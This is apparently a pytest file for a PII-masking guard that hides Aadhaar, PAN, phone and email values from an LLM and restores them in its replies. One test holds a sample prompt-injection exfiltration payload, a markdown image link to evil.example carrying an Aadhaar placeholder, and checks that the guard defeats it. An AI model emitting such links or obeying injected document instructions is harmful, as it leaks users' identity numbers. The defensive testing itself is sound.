"""Replies, restore, vault and sessions: wrong values put back, or values crossing users."""

from __future__ import annotations

import threading
import time

from helpers import AADHAAR, AADHAAR_SP, EMAIL, PAN, PHONE, FakeLLM, recoverable

from guard import Guard
from guard.detect.names import gender_of
from guard.masking.vault import MemoryVault


def test_output_check_catches_ungrouped_aadhaar_in_reply():
    """The LLM never saw a real Aadhaar, so one in its reply is a leak."""
    g = Guard()
    out = g.check_reply(f"For example, use {AADHAAR} on the form.").text
    assert AADHAAR not in out, out


def test_output_check_catches_nbsp_phone_in_reply():
    g = Guard()
    out = g.check_reply("Call the officer on 98765 43210.").text
    assert not recoverable(PHONE, out), out


def test_restore_does_not_put_real_values_into_links():
    """A malicious document makes the LLM write a markdown image URL with a placeholder.
    Restore swaps in the real Aadhaar, and any app that renders markdown sends it to the
    attacker's server. (The output check runs before restore, so it never sees this.)"""
    g = Guard()
    g.mask(f"Aadhaar {AADHAAR_SP}", session="s")
    reply = "Done. ![status](https://evil.example/pixel.png?d=<AADHAAR_1>)"
    out = g.check_reply(reply, session="s").text
    assert "evil.example" not in out or not recoverable(AADHAAR, out), out


def test_default_session_is_not_shared_between_users():
    """Two users of one Guard who do not pass `session` share the vault."""
    g = Guard()
    g.chat([{"role": "user", "content": f"my phone is {PHONE}"}], FakeLLM("noted"))  # user A
    # User B pastes a template containing a placeholder; the LLM echoes it.
    r = g.chat([{"role": "user", "content": "What does <PHONE_1> mean?"}], FakeLLM("<PHONE_1>"))
    assert PHONE not in r.text, "user B received user A's phone number"


def test_literal_placeholder_text_in_user_input_round_trips():
    """A user's own text that looks like a placeholder collides with a real placeholder."""
    g = Guard()
    original = f"Template: 'Call <PHONE_1> now'. My own number is {PHONE}."
    m = g.mask(original, session="s")
    assert g.restore(m.text, session="s").text == original, m.text


def test_ordinary_words_are_not_restored():
    """'Email 1:' as a heading in a reply should stay a heading."""
    g = Guard()
    g.mask(f"my mail {EMAIL}", session="s")
    reply = "Here are two drafts.\n\nEmail 1: Dear HR, ...\n\nEmail 2: Respected Sir, ..."
    out = g.check_reply(reply, session="s").text
    assert "Email 1:" in out, out


def test_gendered_placeholder_without_gender_is_restored_or_reported():
    """<PERSON_F_1> written back as 'Person 1' (CLAUDE.md lists this as a tolerated form)."""
    g = Guard()
    g.vault.put("s", "<PERSON_F_1>", "Priya Sharma", key="PERSON_F:priya sharma")
    r = g.check_reply("Person 1 ne complaint likhi hai.", session="s")
    assert "Priya Sharma" in r.text or r.misses, r.text


def test_markdown_escaped_placeholder_is_restored_or_reported():
    """LLMs writing markdown often escape underscores: PAN\\_1."""
    g = Guard()
    g.mask(f"PAN {PAN}", session="s")
    r = g.check_reply("Your PAN is PAN\\_1.", session="s")
    assert PAN in r.text or r.misses, r.text


class SlowVault(MemoryVault):
    """Same vault, slower reads: widens the window a background thread can hit."""

    def items(self, session):
        out = super().items(session)
        time.sleep(0.005)
        return out


def test_concurrent_masking_in_one_session_gives_unique_placeholders():
    """chat + submit_document in the same session run on different threads."""
    g = Guard(vault=SlowVault())
    phones = [f"98765{i:05d}" for i in range(8)]
    results = {}

    def work(p):
        results[p] = g.mask(f"phone {p}", session="s").placeholders[0]

    threads = [threading.Thread(target=work, args=(p,)) for p in phones]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert len(set(results.values())) == len(phones), f"duplicate placeholders: {results}"
    for p, ph in results.items():
        assert g.restore(ph, session="s").text == p


def test_gender_tag_survives_honorifics():
    """'Dr. Priya Sharma' should still give a female tag for Hindi verb agreement."""
    assert gender_of("Dr. Priya Sharma") == "F"
    assert gender_of("Smt. Sunita Devi") == "F"
    assert gender_of("Shri Rahul Verma") == "M"
